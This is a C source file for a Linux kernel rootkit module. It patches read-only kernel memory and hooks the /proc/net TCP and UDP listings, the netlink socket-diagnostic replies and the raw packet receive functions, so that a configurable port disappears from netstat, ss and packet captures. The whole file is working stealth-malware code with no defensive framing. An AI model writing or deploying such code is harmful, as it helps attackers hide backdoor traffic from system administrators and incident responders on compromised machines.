#include <linux/module.h>
#include <linux/seq_file.h>
#include <linux/string.h>
#include <linux/skbuff.h>
#include <linux/netlink.h>
#include <linux/netdevice.h>
#include <linux/if_ether.h>
#include <linux/ip.h>
#include <linux/tcp.h>
#include <linux/udp.h>
#include <net/sock.h>
#include <net/inet_sock.h>
#include <net/inet_connection_sock.h>
#include <uapi/linux/inet_diag.h>
#include <linux/sock_diag.h>
#include "sys_hooks.h"
#include "ftrace_helper.h"

int hide_port;
module_param(hide_port, int, 0444);

#define ADDR_WINDOW 40

static char needle[8];
static bool needle_ready;

int (*orig_netlink_unicast)(struct sock *ssk, struct sk_buff *skb,
	u32 portid, int nonblock);

int (*orig_inet_sk_diag_fill)(struct sock *sk,
	struct inet_connection_sock *icsk,
	struct sk_buff *skb,
	struct netlink_callback *cb,
	const struct inet_diag_req_v2 *req,
	u16 nlmsg_flags,
	bool net_admin);

int (*orig_udp_sk_diag_fill)(struct sock *sk,
	struct sk_buff *skb,
	struct netlink_callback *cb,
	const struct inet_diag_req_v2 *r,
	u16 nlmsg_flags);

int tcp_filter_init(void)
{
	needle_ready = false;
	if (hide_port <= 0)
		return 0;
	if (hide_port > 65535)
		return -EINVAL;
	snprintf(needle, sizeof(needle), ":%04X", hide_port);
	needle_ready = true;
	return 0;
}

static bool line_is_hidden(const char *line, size_t len)
{
	size_t w = len < ADDR_WINDOW ? len : ADDR_WINDOW;
	size_t nl = strlen(needle);
	size_t i;

	if (!needle_ready || nl == 0 || w < nl)
		return false;
	for (i = 0; i + nl <= w; i++)
		if (!memcmp(line + i, needle, nl))
			return true;
	return false;
}

static int (*orig_tcp4_show)(struct seq_file *, void *);
static int (*orig_tcp6_show)(struct seq_file *, void *);
static int (*orig_udp4_show)(struct seq_file *, void *);
static int (*orig_udp6_show)(struct seq_file *, void *);

static struct seq_operations *patched_ops[4];

static bool patch_ro(unsigned long addr, void *data, size_t len)
{
	if (!mem_rw(addr))
		return false;
	memcpy((void *)addr, data, len);
	mem_ro(addr);
	return true;
}

static int seq_show_filter(struct seq_file *seq, void *v,
	int (*orig)(struct seq_file *, void *))
{
	size_t before = seq->count;
	int ret = orig(seq, v);

	if (ret == 0 && seq->count > before &&
	    line_is_hidden(seq->buf + before, seq->count - before))
		seq->count = before;
	return ret;
}

static int hooked_tcp4_seq_show(struct seq_file *seq, void *v)
{ return seq_show_filter(seq, v, orig_tcp4_show); }

static int hooked_tcp6_seq_show(struct seq_file *seq, void *v)
{ return seq_show_filter(seq, v, orig_tcp6_show); }

static int hooked_udp4_seq_show(struct seq_file *seq, void *v)
{ return seq_show_filter(seq, v, orig_udp4_show); }

static int hooked_udp6_seq_show(struct seq_file *seq, void *v)
{ return seq_show_filter(seq, v, orig_udp6_show); }

static void patch_seq_ops(const char *sym,
	int (**orig)(struct seq_file *, void *),
	int (*hook)(struct seq_file *, void *),
	struct seq_operations **saved)
{
	struct seq_operations *ops = (struct seq_operations *)resolve_sym(sym);

	if (!ops)
		return;
	*saved = ops;
	*orig = ops->show;
	patch_ro((unsigned long)&ops->show, &hook, sizeof(hook));
}

int net_seq_hooks_init(void)
{
	if (!mem_available())
		return 0;

	patch_seq_ops("tcp4_seq_ops", &orig_tcp4_show,
		hooked_tcp4_seq_show, &patched_ops[0]);
	patch_seq_ops("tcp6_seq_ops", &orig_tcp6_show,
		hooked_tcp6_seq_show, &patched_ops[1]);
	patch_seq_ops("udp4_seq_ops", &orig_udp4_show,
		hooked_udp4_seq_show, &patched_ops[2]);
	patch_seq_ops("udp6_seq_ops", &orig_udp6_show,
		hooked_udp6_seq_show, &patched_ops[3]);
	return 0;
}

void net_seq_hooks_exit(void)
{
	int (*orig_arr[])(struct seq_file *, void *) = {
		orig_tcp4_show, orig_tcp6_show,
		orig_udp4_show, orig_udp6_show,
	};
	int i;

	for (i = 0; i < 4; i++) {
		if (!patched_ops[i])
			continue;
		patch_ro((unsigned long)&patched_ops[i]->show,
			&orig_arr[i], sizeof(orig_arr[i]));
	}
}

int hooked_netlink_unicast(struct sock *ssk, struct sk_buff *skb,
	u32 portid, int nonblock)
{
	struct nlmsghdr *nlh;
	struct inet_diag_msg *r;

	if (!hide_port || !skb || skb->len < sizeof(*nlh))
		goto pass;
	if (ssk->sk_protocol != NETLINK_SOCK_DIAG)
		goto pass;
	nlh = nlmsg_hdr(skb);
	if (nlh->nlmsg_type != SOCK_DIAG_BY_FAMILY)
		goto pass;
	if (skb->len < (unsigned int)(NLMSG_HDRLEN + sizeof(*r)))
		goto pass;
	r = nlmsg_data(nlh);
	if (ntohs(r->id.idiag_sport) == (u16)hide_port ||
	    ntohs(r->id.idiag_dport) == (u16)hide_port) {
		int len = skb->len;

		consume_skb(skb);
		return len;
	}

pass:
	return orig_netlink_unicast(ssk, skb, portid, nonblock);
}

int hooked_inet_sk_diag_fill(struct sock *sk,
	struct inet_connection_sock *icsk,
	struct sk_buff *skb,
	struct netlink_callback *cb,
	const struct inet_diag_req_v2 *req,
	u16 nlmsg_flags,
	bool net_admin)
{
	__u32 tail = skb->tail;
	int ret = orig_inet_sk_diag_fill(sk, icsk, skb, cb, req,
		nlmsg_flags, net_admin);
	if (ret > 0 && hide_port > 0 &&
	    ntohs(inet_sk(sk)->inet_sport) == (u16)hide_port)
		skb_trim(skb, tail);
	return ret;
}

int hooked_udp_sk_diag_fill(struct sock *sk,
	struct sk_buff *skb,
	struct netlink_callback *cb,
	const struct inet_diag_req_v2 *r,
	u16 nlmsg_flags)
{
	__u32 tail = skb->tail;
	int ret = orig_udp_sk_diag_fill(sk, skb, cb, r, nlmsg_flags);
	if (ret > 0 && hide_port > 0 &&
	    ntohs(inet_sk(sk)->inet_sport) == (u16)hide_port)
		skb_trim(skb, tail);
	return ret;
}

int (*orig_tpacket_rcv)(struct sk_buff *skb, struct net_device *dev,
	struct packet_type *pt, struct net_device *orig_dev);

int (*orig_packet_rcv)(struct sk_buff *skb, struct net_device *dev,
	struct packet_type *pt, struct net_device *orig_dev);

static bool skb_has_hidden_port(struct sk_buff *skb)
{
	const struct iphdr *iph;
	u8 proto;
	u16 sport = 0, dport = 0;

	if (!hide_port || !skb || skb->protocol != htons(ETH_P_IP))
		return false;

	iph = (const struct iphdr *)skb_network_header(skb);
	if (!iph || iph->version != 4)
		return false;
	proto = iph->protocol;
	if (proto == IPPROTO_TCP) {
		const struct tcphdr *th =
			(const struct tcphdr *)((const u8 *)iph + iph->ihl * 4);
		sport = ntohs(th->source);
		dport = ntohs(th->dest);
	} else if (proto == IPPROTO_UDP) {
		const struct udphdr *uh =
			(const struct udphdr *)((const u8 *)iph + iph->ihl * 4);
		sport = ntohs(uh->source);
		dport = ntohs(uh->dest);
	}
	return sport == (u16)hide_port || dport == (u16)hide_port;
}

typedef int (*rcv_fn_t)(struct sk_buff *, struct net_device *,
			struct packet_type *, struct net_device *);

static int rcv_drop_hidden(rcv_fn_t orig, struct sk_buff *skb,
	struct net_device *dev, struct packet_type *pt,
	struct net_device *orig_dev)
{
	if (skb_has_hidden_port(skb)) {
		kfree_skb(skb);
		return NET_RX_DROP;
	}
	return orig(skb, dev, pt, orig_dev);
}

int hooked_tpacket_rcv(struct sk_buff *skb, struct net_device *dev,
	struct packet_type *pt, struct net_device *orig_dev)
{
	return rcv_drop_hidden(orig_tpacket_rcv, skb, dev, pt, orig_dev);
}

int hooked_packet_rcv(struct sk_buff *skb, struct net_device *dev,
	struct packet_type *pt, struct net_device *orig_dev)
{
	return rcv_drop_hidden(orig_packet_rcv, skb, dev, pt, orig_dev);
}
